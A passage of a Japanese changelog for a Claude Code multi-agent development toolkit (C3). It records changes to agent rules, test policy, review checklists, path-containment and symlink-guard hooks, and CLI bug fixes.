  作成・変更・削除するものであることを明記した。既存テストへの向き合い方を 3 段に分け、(1) 直前の Red が
  書いたテストは実装タスクが変更しない (2) assert が測っている性質（期待値）は変えない (3) 呼び出しの形
  （署名・引数の数・タプルの形・ヘルパ名・型注釈・インポート）は機械的に直してよく report に申告する、とした。
  `plan-design-guidelines.md` にルール 21（既存テストの扱いの指示）を追加し、`tasks[].prompt` に
  「既存テストを変えない」「既存の行に触れない」といった不可侵と読める文言を書かないことを求め、代わりに
  TDD の各タスクへ 3 段への参照 1 行と、実装タスクへ段 3 の申告要求を書くことを規定した
- `tests/skills/test_existing_test_policy.py` を新規追加し、(a) `.claude/CLAUDE.md` に「テストとプロダクトの
  関係」の見出しが存在すること (b) `plan-design-guidelines.md` にルール 21 の見出しが存在すること
  (c) `.claude/agents/planner.md` にルール番号範囲のハードコードが存在しないこと、を機械検証する
- ルール 21 の段 3（呼び出しの形の機械修正）の申告要求を強化した。実装タスクの返却報告に「変更箇所の diff」を
  含めることを求め、さらに実装タスクの `writes` に既存テストファイルを含む計画（＝段 3 が発火しうる計画）に限り、
  確認タスクの `prompt` に段 3 の申告と実 diff の突合を書くよう求めた。段 3 の許可は自己申告であり、申告の
  妥当性を見る主体が無いと段 2 の禁止が実効しないため
- `tests/skills/test_existing_test_policy.py` の判定を 2 点狭めた。(a) ルール 21 のキーワード判定に右側の数値境界を
  加え、「ルール 210」「ルール 219」のように右に数字が続く文字列に当たらないようにした（`（ルール 210）` の見出し
  だけを置いた偽ルートで不充足になる負の対照を常設した）(b) リポジトリルートの解決で環境変数の値を realpath で
  正規化（シンボリックリンク解決後）してから使い、解決後が実在するディレクトリでない場合は明示的に失敗する
  ようにした。いずれも判定が狭くなる方向のみで、既存の検査を緩めていない

### 変更

- `.claude/agents/planner.md` のルール番号範囲のハードコード（「ルール 1〜20」）を撤去し「全ルール」という
  番号非依存の表現に変えた。ルール追加のたびに番号を追随させる運用を無くし、陳腐化する形そのものを消した
- 段 3 の申告項目（変更箇所の diff）を `.claude/CLAUDE.md` の段 3 本体に配置し、planner 経由ではない
  全エージェントが参照できる形にした。これにより plan-report の prompt 経由でなく CLAUDE.md 自動注入経由で
  申告要求に到達する
- 段 3 の申告と実 diff の突合を `.claude/skills/dev-workflow/SKILL.md` の D-3 にも配置し、
  plan-design-guidelines.md のルール 21 に加えて dev-workflow フェーズの直接起動経路（plan-report 非経由）にも
  届く形にした。段 3 の許可が自己申告のみでは実効しない問題を両経路で対策
- 段 3 の統制の前提を転換した。経路ごとに手順書へ 1 文ずつ配線する方式は、周回のたびに新しい経路（plan 経路 →
  直接起動経路 → bug-fix モードの D-3）が見つかり配線漏れを生んだため、受け取り側の突合義務を
  `.claude/CLAUDE.md` 段 3 の 1 箇所へ集約した。同ファイルは全 role へ自動注入されるため経路の数え上げが不要になる。
  あわせて経路ごとの個別配線 2 箇所（`dev-workflow/SKILL.md` 通常 D-3 の 1 文、`plan-design-guidelines.md`
  ルール 21 の突合箇条）を撤去し、同じ義務が複数箇所に存在してドリフト源になる状態を解消した

## [2.78.0] - 2026-09-13

### 追加

- **architect の設計着手時に「既存機能の棚卸し」を必須工程として追加した**（GitHub Issue #5 を起点とする）。
  `.claude/agents/architect.md` の Before に、要件が触れる層の公開インターフェース（言語・スタックに応じた
  関数・クラス・モジュール・設定・hook・CLI 等）とその doc を読み、「既にある機構」「既に保証されている性質」
  「既に禁じられている形」を列挙してから設計に入る工程を置いた。During には「同じ観測・同じ保証を既に持っている層が
  無いか」を新機構の設計前に 1 度問う項を、After には architecture-report の frontmatter に `revision:` を書く項を
  追加した。既存機構を見落としたまま設計に入ると、既にある保証の再発明・既に禁じられている形の再導入が
  実装フェーズまで露見せず手戻りになるため、設計工程の内側へ前倒ししたもの
- `design-rubric.md` の Step 1 を「既知情報の取り込みと既存機能の棚卸し」に拡張し、手順 5 点（射程の特定・現物の
  Read・3 分類での列挙・「無い」の申告・出力契約）と出力契約を定めた。出力契約は、棚卸し節の識別規則
  （`##` 見出し行にキーワードを含む節・逐語一致は求めない）、適用対象と判定キー（frontmatter の `revision:` が
  無いか 1 なら新規設計＝対象、2 以上の改訂版は対象外）、必須内容 (a) 射程 (b) 3 分類の列挙 (c) 採用しなかった
  既存機構とその理由 (d) 「無い」と判断した対象と探索射程、および「該当なし」の場合も節を省略しない下限で構成する。
  Step 4 の self-check にも棚卸し節と `revision:` の点検を追加した。床 4 観点の表・Step 2・Step 3 は変更していない
- `design-critic-rubric.md` のレンズ 3（抜け漏れ）の着眼点に「`既存機能の棚卸し` の欠落」を 1 項追加し、判定基準に
  識別規則・欠落 5 種（節の不在／射程／3 分類の列挙／採用しなかった既存機構の理由／「無い」の探索射程）・
  適用対象（`revision:` 無しまたは 1 のみ・前版は辿らない）を明記した。併せて `.claude/agents/design-critic.md` の
  Before に、棚卸し節が挙げた対象と設計が新設する機構の現物を突き合わせる工程を追加した。書き手側の宣言だけでは
  工程が守られたかを誰も確認しないため、既存の C-3 設計監査ゲートで検査する形にしたもの（hook は新設しない）。
  finding ID 体系・レンズ数・出力形式・レンズ 1 の判定基準は変更していない
- `dev-workflow` SKILL.md の「B-1〜B-2: 動的設計確認」の要点に、床 4 観点の確認前に棚卸しを行う 1 行を追加した
  （手順は design-rubric.md 側の SSOT を参照する）

### 変更

- 「無い」と判断するときの判定規律は `.claude/rules/judgment-principles.md` §2 をフルパス参照で指す形に統一し、
  規律本文は複写していない。参照先が Claude Code / OpenCode では自動ロードされる一方 Codex / Cursor へは
  写像されないため、パス文字列を明示して明示 Read の経路を開いている

## [2.77.0] - 2026-09-09

### 追加

- **`code-review-checklist.md` の必須チェック項目（全作成物共通）に「リソース管理」節を新設した**
  （`[CR-RS-001]`〜`[CR-RS-004]`）。取得したリソース（ファイル・DB接続・ソケット・サブプロセス・
  一時ファイル）の正常系・異常系両方での解放、登録したもの（イベントリスナー・タイマー・
  シグナルハンドラ・購読・コールバック）の解除、無制限に増加するコレクション・キャッシュ・
  バッファの有無、長時間稼働・ループ反復でのメモリ使用量の単調増加、の 4 観点を作成物の種別を
  問わない共通項目として立てた。
  従来メモリリークに関する観点は作成物別チェック項目の `[CR-FE-002]`（フロントエンド向け）にしか
  存在せず、バッチ処理・Web API バックエンド・ライブラリのリークには該当 ID が無かった。
  `[CR-BC-003]` はピーク使用量、`[CR-E-003]` は異常系のリソース解放を見る項目であり、
  時間経過に伴う累積を射程に含まない。実利用先（業務バッチ）で code-reviewer / security-reviewer
  とも 0 指摘で通過したメモリリークが外部レビューで検出された事例を受けた是正

### 変更

- `[CR-FE-002]` と `[CR-BC-003]` に射程の相互参照を追記した。`[CR-FE-002]` は
  「フロントエンド固有の具体化であり、リーク全般は `[CR-RS-001]`〜`[CR-RS-004]` で確認する」を、
  `[CR-BC-003]` は「ピークメモリ使用量」への限定と「時間経過に伴う単調増加は `[CR-RS-004]`」を
  明示した。「メモリリークはフロントエンド固有の関心事」という誤読が今回の見落としの構造要因で
  あったため、共通項目の新設と併せて射程を明文化したもの

## [2.76.0] - 2026-09-04

### 追加

- `.claude/CLAUDE.md` に「根本解決の原則（監査・レビューを通すための対応をしない）」節を追加した。
  監査（C-3）・レビュー（E）・テストの指摘に対し、指摘を消すためだけの対応（言い換え・周辺の付け足し・
  機構の差し替え）を禁じ、根本問題を 1 文で書いてそれを解く手段を採る原則 5 項目と、判断の手順 5 段階
  （根本問題の 1 文化 → 解く/隠すの仕分け → 修正範囲が大きくても設計・計画に載せる → 一次資料と再現実験で
  裏取り → 根本問題が解けたことを実測で示す）を定めた。対症療法しか取れない場合は理由を明記し、
  根本解決へ戻るトリガーをセッションファイルの残タスクに残す。是正ループの打切条件（3 連続で前提を疑う）は
  dev-workflow E-3 を唯一の正本とし、本節には重複記述を置かない。利用先プロジェクトで運用して不足と
  判明した規約を C3 本体へ取り込んだもの

### 変更

- `parallel-agents` skill の `model:` 指定規則と `docs/spec/02-hooks.md` の tier_autoapply 仕様表に、
  Claude Code v2.1.257 で追加された環境変数 `CLAUDE_CODE_SUBAGENT_MODEL_FORCE` の注意を追記した。
  同変数が設定されていると per-spawn の `model:`（hook 注入・明示指定とも）と agent 定義の `model:` が
  ハーネス側で無視され、tier_autoapply が記録した tier と実適用モデルが乖離する。C3 は同変数を設定しない
  （`CLAUDE_CODE_SUBAGENT_MODEL` は v2.1.251 以降既定値扱いで注入が優先されるため影響なし）

## [2.75.0] - 2026-08-16

### 追加

- **`c3 init` のテンプレート展開（`_copytree`）に symlink / NTFS ジャンクション防御を追加した**:
  各 entry の realpath が「コピー元ルートの realpath ＋ 相対パス」と完全一致することを検査し、
  一致しない entry（symlink・ジャンクション・壊れたリンク）はコピーせず stderr へ 1 件 1 行の警告を
  出してスキップする。`is_symlink()` 単体判定はジャンクションに `False` を返すため採用せず、
  realpath 完全一致方式に一本化した。比較の両辺とも realpath 済みのため、コピー元ルート自体が
  リンク経由（macOS の `/tmp` 等）でも全件スキップに縮退しない。加えて:
  - entry 側の realpath が `OSError`（`ELOOP` 含む）を送出した場合は「リンク疑い」として
    警告付きスキップに倒す（fail-soft・`c3 init` 全体は異常終了しない。ルート側の解決不能は
    テンプレート根本の異常のため従来どおり例外で停止する）
  - `shutil.copy2` 直前にリンク再検証を行い、検査とコピーの間の差し替え（TOCTOU）の窓を狭めた
    （残余の窓は脅威モデル上許容・docstring に記録）
  - 性質テスト `tests/test_cli_init_symlink_guard.py` を新設（symlink 系・ジャンクション実測・
    ルートをリンク経由で渡す回帰ガード・例外系/再検証の検知テストを含む）。ジャンクション/リンク作成の
    テストヘルパー `_make_link` は `tests/conftest.py` へ共有化した
- `.claude/hooks/statusline.py` の reconfigure 保護テスト
  `tests/hooks/test_statusline_reconfigure_guard.py` を新設した（`reconfigure` 属性を持たない
  ストリーム環境でも hook のロードがクラッシュしないこと）

### 変更

- `.claude/hooks/statusline.py` のストリーム reconfigure を canonical 順序（stdin→stdout→stderr）＋
  `try/except AttributeError` の確立イディオムへ統一した（配布 hook 22 本で唯一の無保護だった）
- `README.md` / `docs/getting-started.md` の前提条件に仮想環境（venv）の作成手順を追加した。
  PEP 668（externally-managed-environment）環境で素の `pip install` が失敗する旨と、
  隔離環境の但し書き 3 点（Claude Code を起動するシェルでも同じ venv を activate すること・
  `pipx install claude-code-conductor` の代替・同一シェルでの `c3 doctor` による PATH 解決確認）を明記した
- root `.gitignore` に `.claude/pytest_temp.ini` のガード行を追加した（2026-05-02 に agent 作業残骸として
  混入し v0.4.2 で削除＋`EXCLUDE_PATTERNS` ガード化された経緯の git 側の対）。これに伴い
  `tests/test_three_file_sync.py` の許容リスト A から同エントリを削除し、実効検査件数の下限を
  16 / 16（遊びなし）へ締めた

## [2.74.0] - 2026-08-15

### 追加

- **3 ファイル同期（`.gitignore` / `_excludes.py` / `pyproject.toml`）を機械検証化した**:
  `tests/test_three_file_sync.py`（検査）と `tests/_sync_semantics.py`（検出器・引数注入の
  純粋関数）を追加した。これまで `.dev/hooks/_sync_check.py` の警告（編集時の注意喚起）しか
  無かった辺を、CI / フルスイートで機械判定する:
  - 辺 1: `_excludes.py` の `EXCLUDE_PATTERNS` / `KEEP_PATTERNS` と root `.gitignore` の意図一致を、
    表記の一致ではなく**挙動の一致**（プローブパス＋`git check-ignore` の実挙動／`should_skip`）で
    双方向に検証する
  - 辺 2: `KEEP_PATTERNS` と `pyproject.toml` の sdist force-include を双方向に検証する
    （救済漏れと、用途不明な force-include キーの増殖の両方を検出）
  - 辺 3: sdist exclude の `.claude/` エントリが `should_skip` の意図と整合することを検証する

  意図的差分は理由文字列必須の許容リストとして明示し、実効検査件数の下限・許容リスト件数を
  凍結して「何も検査していないのに緑」になる退化を塞いでいる。
  `.dev/hooks/_sync_check.py` は編集時の即時フィードバック層として存置する。

### 変更

- `/CLAUDE.md` §2 と `.claude/docs/config-policy.md` §6 に、上記の機械検証 2 本と
  許容リスト・件数定数群の同時更新の運用を追記した（**配布元 C3 のリポジトリ専用の検査**である旨の
  但し書き付き。配布元 C3 が公開する wheel に `tests/` は含まれず利用先プロジェクトには配置されないが、
  配布元 C3 が PyPI へ公開する第二の成果物である sdist には `tests/` が含まれる。sdist は PyPI で
  公開されるため `tests/` 配下の内容は第三者が閲覧可能であり、機密情報を書いてはならない）。

## [2.73.0] - 2026-08-15

### 追加

- **リリース前 wheel 実体検証を CI 機械化した**: `scripts/verify_wheel.py`（配布元専用 dev ツール・
  wheel/sdist 非収録）を追加し、`.github/workflows/test.yml` に `wheel-check` job を新設した。
  公開経路と同じビルド（sdist 経由）で作った wheel の中身が `src/c3/_excludes.py` の意図
  （EXCLUDE 不混入・KEEP 全件存在・`breaking-changes.txt` 在／`state/c3_version.txt` 不在）と
  一致するかを毎 push 検証する。exit code は 0 = PASS / 1 = 違反 / 3 = 検証不能。
  「除外フィルタが実際には何も落としていないのに緑」になるのを防ぐため、
  `.claude/state/setup_done.flag` を sdist にだけ注入する正の対照を組み込んでいる。
- sdist（第二の公開成果物）側の EXCLUDE 混入検査と対照サイズ検査を追加
  （違反種別 `SDIST_EXCLUDE_VIOLATION` / `CONTROL_NOT_EMPTY`）。違反 detail のサニタイズは
  正本 `.claude/hooks/_hook_utils.py` の `_TERMINAL_SANITIZE_RE` と同一の全クラス
  （C0/DEL/C1・ゼロ幅・行区切り・双方向制御・BOM）へ被覆拡張し、sdist member は
  種別（file/link/dir）で検査対象を振り分ける（EXCLUDE 名前検査は file+link・
  候補件数の母数と対照系検査は file のみ・dir は全検査の対象外）。

### 修正

- **KEEP 対象の `.gitkeep` が公開 wheel に届いていなかった問題を是正した**: `KEEP_PATTERNS` が
  配布対象と定めている `.claude/memory/sessions/.gitkeep` と `.claude/tmp/.gitkeep` を新規作成し、
  root `.gitignore` のディレクトリ形除外（否定行が効かない形）を `dir/*` 形＋否定行へ直した。
  この是正により、既存の `.claude/memory/archive/.gitkeep` も新たに git 追跡対象になった。
  あわせて `pyproject.toml` の sdist force-include で `reports/.gitkeep` /
  `memory/sessions/.gitkeep` / `tmp/.gitkeep` を救済し、sdist 経由の公開 wheel に KEEP 8 件が
  すべて入るようにした（これまでの公開 wheel は `reports/.gitkeep` 等を欠いていた）。

## [2.72.0] - 2026-08-14

### 破壊的変更

- **C3 独自の `PermissionRequest` hook 一式を削除した**: `.claude/hooks/permission_handler.py` /
  `.claude/hooks/permission_handler_toast.py` / `.claude/permission_rules.json`、および
  `pyproject.toml` の `[notify]` extra（`windows-toasts` 依存）。失うものは auto_allow による
  自動承認・承認待ちの OS 通知（Windows トースト承認 UX）・`[notify]` extra。代替は上流
  Claude Code の auto mode（Pro/Max/Team の新規セッション既定。**Enterprise/API/cloud の展開前・
  既存セッションは対象外**）と `permissions.allow`（書式互換）、上流の通知設定。
  移行手順（`c3 update` 実行中の視点で記述）:
  1. `c3 update` 実行中にこの案内を見た時点では `settings.json` は新版へ更新済みだが、
     旧ファイルの削除はまだ確定していない（直後の削除プロンプトは `[y/N]`・既定 N）
  2. まだ転記していない場合: 削除プロンプトで N（既定）を選び、
     `.claude/permission_rules.json` の `auto_allow` を `.claude/settings.local.json`
     （個人設定・共有の `settings.json` ではない）の `permissions.allow` へ転記してから
     `c3 update` を再実行して y で削除する。書式は同一のためそのまま転記できる
  3. 但し書き: 上流はコマンドセパレータ（`&&` `||` `;` `|` `|&` `&` 改行）で分割した
     各サブコマンドを独立に照合する（公式ドキュメント確認済み（2026-08-14））。
     ただしコマンド置換（`$()` やバッククォート）の扱いは未確認のため、
     `Bash(git *)` 等の広いワイルドカードはそのまま転記せず、必要最小のプレフィックスへ狭めること
  4. auto mode が既定でない・使わない環境（Enterprise/API/cloud の展開前・既存セッション・
     手動運用）では `permissions.allow` への転記が実質必須
  5. `pip uninstall windows-toasts` 可。転記漏れは git 履歴から回収可能
  詳細は `.claude/docs/config-policy.md` を参照。

## [2.71.1] - 2026-08-14

### 修正

- **`c3 ask` の Windows 非対話判定が機能せず無限ハングする欠陥を修正した**（v2.71.0
  「既知の問題」の解消）。`sys.stdin.isatty()` が Windows で stdin を NUL / `/dev/null` へ
  リダイレクトした場合にも True を誤返却し、`--response` 未指定で exit 1 にならず
  `msvcrt.getwch()`（実コンソール直読み）で無限ハングしていた。判定を
  `stdin_is_interactive_console()`（Windows は GetConsoleMode で実コンソール接続を判定・
  POSIX は従来どおり `isatty()`）へ置換し、入口ゲートと対話パス直前の二重ゲートを
  同一判定へ統一した
- 判定ヘルパーを共有モジュール `src/c3/_terminal.py` へ移設し、関数全体を一箇所集約で
  fail-closed 化した（想定外例外でも非対話扱い＝exit 1 契約を維持・KeyboardInterrupt /
  SystemExit は伝播。`question.py` 側は re-export でシーム維持）
- `_read_key` の POSIX 分岐に空読み EOF ガードを追加した（EOF 時のビジーループを解消し
  既存の exit 1 経路へ接続）
- `docs/cli-reference.md` の v2.71 既知問題注記を修正後の実挙動へ更新した

### 内部

- `tests/test_cli_ask.py` に回帰・凍結テスト計 17 件を追加した（修正前状態での赤化実証・
  内部依存注入による fail-closed 凍結・Windows 限定 subprocess+timeout 統合テストを含む。
  フルスイート 3322 緑・CI 全緑 run 31755508514）

## [2.71.0] - 2026-08-14

### 追加

- **判定・検証の判断原則を `.claude/rules/judgment-principles.md` として新設した**（配布物・
  rules 再帰自動ロードで全 role のコンテキストへ常時注入）。3 規律: ①「現状 0 hit だから
  実装しない」判断はせず安全側に倒す ②到達可能性は「参照 0 件」でなく「発火しうる経路が
  無い」で判定する（当たるべき経路＝動的ロード / subprocess / 名前写像 / 設定 JSON 登録・
  monkeypatch 対象の導出タイミング・ローカル skip テスト・探索ツールの射程明示）
  ③機械走査を名乗るときの 3 点申告（走査対象形式の全数・版順の根拠・検証が測る性質）。
  実在検査は reachability-map への行追加により既存テスト（`test_reachability_map.py`）が担保
- **dev-workflow フェーズ E-3「裁定の判断基準」に第 5 項を追加した**: 実行で確かめられる
  指摘（組み合わせロジック・件数の主張・走査結果）は試作・実データで裏取りしてから
  差し戻しへ翻訳する。自分の是正案も裏取りの対象に含める
- **E-3 に「是正ループの打切条件」を追加した**（E 周回・計画監査サイクル共通）: 是正が
  新たな欠陥を生む周回が同一スライス内で 3 連続したら、周回を重ねず前提そのものを疑う。
  打切の信号は周回数ではなく「前提が一度も疑われていない」こと。自律運転中は「情報不足の
  質問」の関所としてユーザーへ停止確認する。C-3 ステップ 5 からも参照
- **`docs/cli-reference.md` に未文書化だった CLI 仕様 14 件を追記した**: `c3 init --target` /
  `--git` / `--no-git` と TTY 同意プロンプト、`c3 update --target` / `--yes` と付随処理 4 点
  （breaking changes 表示・MAJOR 承認・deletions 削除・checkpoint 更新）、`c3 doctor --quiet`、
  `c3 tier stats --role`、`c3 recall --target`、`c3 metrics` の入力検証と上限、`c3 ask` の
  exit code 表、`c3 plan waves` の exit 2、環境変数 `C3_DB_PATH` / `NO_COLOR`、サブコマンド
  未指定・不正名と argparse 引数検証の exit 2

### 修正

- reachability-map（到達可能性マップ）に表の前提注記を追加した（Claude Code 前提・
  OpenCode adapter は `.claude/rules/` 直下と `.claude/CLAUDE.md` のみ埋め込む・Codex /
  Cursor への到達は Platform Compatibility を参照）
- `.claude/CLAUDE.md` の Platform Compatibility に「Codex / Cursor の生成物には rules は
  写像されない」の限界告知を追加した
- `.claude/docs/config-policy.md` の配布判断マトリクス カテゴリ #4（rules）の「配布元では
  0 件」を実態（`judgment-principles.md` 1 件）へ更新した

### 既知の問題

- `c3 ask` は Windows で stdin を NUL / `/dev/null` へリダイレクトした場合に非対話判定
  （`sys.stdin.isatty()`）が誤判定となり、`--response` 未指定だと exit 1 にならず対話待ちで
  ハングする（E-0 実行検証の実測で発見・`docs/cli-reference.md` に注記済み）。非対話実行では
  常に `--response` を指定すること。コード修正は別スライスで対応予定

## [2.70.0] - 2026-08-13

### 追加

- **E-0（実行検証判定）に「省略の出口（HITL 専用）」を追加した**。E-0 が NEEDS_VERIFY を
  返しても、当該ワークフロー内の test-report に検出対象への実行検証の実績があると
  **実物の Read で確認できた場合に限り**、証跡（test-report のファイル名・実績が記録されて
  いる節〔節名は問わない〕・検証内容の要旨・E-0 判定の件数）を提示して AskUserQuestion
  （「省略する」「実行検証を行う」の 2 択）で確認できる。省略可否を決めるのはユーザーであり、
  LLM の役割は実績確認・証跡提示・回答記録の 3 点に限る（機械的な適格判定・鮮度判定は
  持たない）。従来はこの状況（修正タスク自身が実行検証を内包しているのに E-0 が重複要求する。
  実発生 2 回）を定義されていないアドホック裁定で回避していた
- 省略成立時は E-0 判定行に `省略(既検証: {ファイル名} ユーザー承認済)` の証跡が残る
  （基本書式は保持・末尾追記のみ。拡張書式は HITL 専用で自律モードは基本書式のまま）

### 変更なし（明示）

- **既定挙動は従来どおり**（破壊的変更なし）。実績が確認できない・判断に迷う場合は質問を
  出さず従来どおり tester を起動する（fail-safe）。UNKNOWN は対象外。**自律モードでは本出口を
  適用しない**（autonomous-mode の「例外なく tester を起動する」規定は不変更）

### 内部

- `tests/skills/test_e0_verification_exit.py` を新規追加（P1〜P8 の文言凍結。行頭アンカーに
  よる節範囲切り出し・UNKNOWN 除外の負の対照・autonomous-mode 側文言の回帰ガードを含む）
- 設計過程の記録: 当初の自動省略設計（機械的文書条件による LLM 自動判定）は C-3 監査
  3 サイクル連続で新造欠陥を生み（DC 計 48 件）打切・1 問ゲートへ前提転換した
  （architecture-report ADR-8）

## [2.69.0] - 2026-08-13

### 修正

- **`tier_autoapply.py` のロック機構を非ブロック試行＋ms リトライへ置換した**（フレーキー根治・
  学習記録の行消失の構造的排除）。従来の `msvcrt.locking(LK_LOCK)` は CRT 仕様で「1 秒間隔
  リトライ・10 回で OSError」のため、複数 agent の同時起動時に待機側のリトライが 1 秒境界に
  同期するロックコンボイが発生し、リトライを枯渇した個体が無ロック追記フォールバックに落ちて
  **他プロセスの追記行を上書き消失させる**実欠陥があった（`TestConcurrency` の非決定的失敗
  〔2026-08-04 起票〕の根本原因。実運用の parallel-agents wave 一斉起動でも発生しうる）。
  新実装は LK_NBLCK / `LOCK_EX|LOCK_NB` の非ブロック試行＋ms 粒度リトライ（20ms 間隔＋
  0〜20ms ジッターで脱同期・`time.monotonic()` 基準の締切 5 秒）で、実測でコンボイ・行消失とも
  消滅（42 回反復失敗 0・20 並列時の最大取得待ち 0.109 秒）

### 変更

- **ロック取得失敗時の無ロック追記フォールバックを全廃し断念設計へ変更した**。ロック競合が
  締切 5 秒を超えた場合、当該 1 行の記録を断念して stderr に固定文言を出す（学習記録 1 行の
  欠落に留まり、他プロセスの行を壊さない）。記録処理到達後の断念 4 経路
  （`reason=deadline` / `reason=lockfile-open-failed` / `reason=mkdir-failed` /
  `reason=write-failed`）すべてが固定文言の stderr 証跡を持つ（沈黙断念ゼロ・外部由来文字列は
  含めない）。記録の断念は tier 機械適用（model 注入）に影響しない
- hook の最悪ブロック時間は従来の約 10 秒から締切 5 秒へ半減した

### 内部

- `tests/hooks/test_tier_autoapply.py` に P1〜P5 の性質テスト群・断念 4 経路の完全一致固定・
  実競合下のジッター検証（jitter=0 対照で赤化する検知力を実証済み）・ADR-5 / mkdir / write の
  回帰網を追加（52→56 テスト）。`TestConcurrency` は判定コード不変
- `docs/spec/00-index.md` の凍結宣言に注記 1 行を追加（02-hooks.md / 05-state-db.md の
  ロック記述は旧実装前提である旨）

## [2.68.0] - 2026-08-13

### 破壊的変更

- **レポート書き先ガード hook `report_path_guard.py` を新設した**（配布物・`.claude/hooks/`・
  `.claude/settings.json` の PreToolUse Write に登録）。レポート 9 prefix
  （requirements-report- / architecture-report- / plan-report- / design-review-report- /
  code-review-report- / security-review-report- / test-report- / debug-analysis- / debug-needed-）
  で始まる basename の Write を検査し、以下の逸脱を exit 2 で block する:
  - 封じ込め: 書き先が `.claude/reports/` 直下でない（名前判定＋realpath/samefile 実体照合の
    二層 AND・fail-closed。許可 root は cwd と `CLAUDE_PROJECT_DIR` の 2 系統）
  - 上書き: タイムスタンプ形式（`{prefix}YYYYMMDD-HHMMSS.md`）の既存レポートへの Write
    （task_id 形式の既存上書きは wt_* リトライの正規経路のため許可）
  - 形式: strict-4（requirements / architecture / plan / design-review）の
    非タイムスタンプ命名での新規作成
  **利用先への影響**: 対象 prefix で始まる名前の一般ファイルを `.claude/reports/` 外へ
  Write する操作が block されるようになる。回避が必要な場合は環境変数
  `C3_REPORT_GUARD_DISABLE=1` で無効化できる（settings.json から登録を外す恒久対処も可）

### 変更

- **`report_contract_check.py`（PostToolUse Write warn）の検査を strict-4＋loose-3 へ拡張した**。
  従来のタイムスタンプ契約 4 種（strict-4 厳密検査）に加え、code-review / security-review / test の
  3 種はタイムスタンプ形式または task_id 形式のどちらかを許容する緩検査で warn する。
  prefix 一致判定は正規化 basename・形式判定は元 basename という分割ポリシーを
  report_path_guard と統一した
- 共有ヘルパー `STRICT4_PREFIXES` / `timestamp_pattern()` を `_hook_utils.py` へ追加した
  （`re.ASCII` で全角数字偽装を防止・strict-4 定義の二重管理を解消）

### 記録

- リリース前 E2E 実測（2026-08-13・セッション再起動後）: block 側（封じ込め違反）・allow 側
  （新規タイムスタンプ名の通過・stderr なし）・上書き block を親セッションで、
  封じ込め block / worktree 内 reports 直下の許可を worktree agent で確認。
  前スライスの台帳 deferred 2 件（SR-V-002 / SR-AI-001・2026-08-11）を resolved 化

## [2.67.0] - 2026-08-11

### 変更

- **developer / tester（wt_ ペア含む 4 本）の Workflow Before を統一優先順位型へ改訂した**（配布物・`.claude/agents/`）。
  「プロンプトにタスク定義（plan の prompt 本文）が含まれている場合はそれに従う。無い場合は plan-report を Read」
  の優先順位に置換し、worktree 起動（`.claude/reports/` が gitignored で plan-report が不在）でも
  Before 指示が成立するようにした（DC-AS-005・台帳 id 1669 の構造矛盾解消）。
  本体と wt_ バリアントは同一文言のため `tests/test_wt_agent_sync.py` の許容パターン変更は不要
- **reviewer / tester の After に「plan の prompt でファイル名指定時はそれに従う」但し書きを追加した**（配布物・
  `tester.md` / `wt_tester.md` / `code-reviewer.md` / `security-reviewer.md`）。
  封じ込め条件付き: `.claude/reports/` 直下・当該レポート種別プレフィックス一致のファイル名に限り従い、
  範囲外の指定・既存の別レポートを上書きする指定には従わず既定の採番手順へフォールバックする。
  `dev-workflow/SKILL.md` の D-1/D-3/D-5 tester 起動文言 3 箇所も同但し書きへ追随
- **`docs/spec/00-index.md`（凍結スナップショット・配布外）の凍結宣言ブロックへ注記 1 行を追加した**。
  Before 改訂により `03-agents.md` の「入力」欄が旧記述になったことを記録（本文は凍結裁定に従い無編集）

### 記録

- レビューは E 3 周＋C-3 監査 1 回で収束。3 周目 SR の Medium 2 件
  （封じ込め条件の機械強制なし・判定主体が LLM 自身の自己参照構造）は文言是正では解消しない構造要求のため
  打切裁定とし、「agent 出力先パスの機械封じ込め hook」を独立スライスとして起票（台帳 deferred 記録）

## [2.66.0] - 2026-08-11

### 破壊的変更

- **`record_review_decision.py` の `--severity` を必須引数にした**（配布物・`.claude/skills/dev-workflow/scripts/`）。
  省略すると argparse エラー（exit 2）で記録されない。値の語彙検証は従来どおりフェイルセーフ
  （`critical/high/medium/low` 以外は stderr 警告＋severity=NULL で記録続行）。
  あわせて `--finding` は strip 後空文字を明示エラー（exit 2・記録しない）にした。
  非 0 exit を返すのはこの 2 系統のみ（checklist-id 不正・import 失敗・insert 失敗は従来どおり exit 0）。
  **移行**: 旧コマンド例（`--severity` なし）は `--severity {critical|high|medium|low}` を付与すること。
  呼び出し規約（`dev-workflow/SKILL.md` / `autonomous-mode/SKILL.md`）と docstring Usage / help は追随済み。
  v2.55.0 の「省略時完全後方互換」宣言は本バージョンで撤回（凍結テストは意図的に反転）

### 追加

- **hooks のパスガードに Unicode 正規化（NFC）を導入した**（配布物）。
  - `patterns_guard.py`: resolve 適用後の比較両辺へ NFC を適用（macOS 等の NFD 表現パスで保護が
    沈黙する fail-open を解消・台帳 id 925）
  - `worktree_guard.py`: 判定を純関数 `decide_containment` へ切り出し、二層 AND
    （第 1 層=NFC 正規化後 prefix 判定・第 2 層=実在する最深祖先から根方向への `samefile` 祖先鎖照合）で
    「NFD 名の別 worktree を同一視する境界越え」を塞いだまま表現差の誤ブロックを解消。
    NUL 混入パスの明示ブロック（Windows では realpath が NUL 保持で成功する実測に対応）と
    fail-closed 異常系（判定不能は exit 2）・TOCTOU 受容 docstring を追加
- **wt_* agent 定義の同期検査を新設した**（`tests/test_wt_agent_sync.py`）。本体 3 本との差分が
  既知の意図的変換 9 カテゴリのみであることを行単位で検査する。導入時に実在の同期漏れ 1 件
  （`wt_tester.md` の閉じ括弧）を検出・是正した
- **agent-memory 肥大ガードを全ファイル射程へ拡張した**（配布物・`stop.py`）。
  従来の索引 `MEMORY.md` 決め打ち（25KB/200 行・injection 予算）に加え、サブディレクトリ含む
  全 `*.md` を再帰走査し個別ファイルは `AGENT_MEMORY_FILE_LIMIT_BYTES = 100KB` 超過で警告
  （2 しきい値制・台帳 id 868）。警告文の外部由来文字列は連結前の各パス要素ごとにサニタイズ・
  64 文字上限を適用し、symlink / NTFS junction は reparse tag 判定で辿らない（索引自体がリンクの場合も対象）
- **NUL 境界 lint の走査層を拡張した**（`tests/test_nul_boundary_lint.py`）。
  必須層に `scripts/**/*.py`・`hatch_build.py`、任意層に `.dev/hooks/**/*.py`（存在時のみ）を追加。
  `scripts/audit_review_decisions.py` の SQL 組み立てを 2 文に分割（生成 SQL 不変）して
  allow マーカーを付与（台帳 M-3 残の解消）
- **端末表示サニタイズを共通ヘルパーへ統一した**（`_hook_utils.sanitize_for_terminal`）。
  除去集合を C0/C1/DEL＋ゼロ幅（U+200B-200F/FEFF）＋行分離（U+2028/2029）＋双方向制御
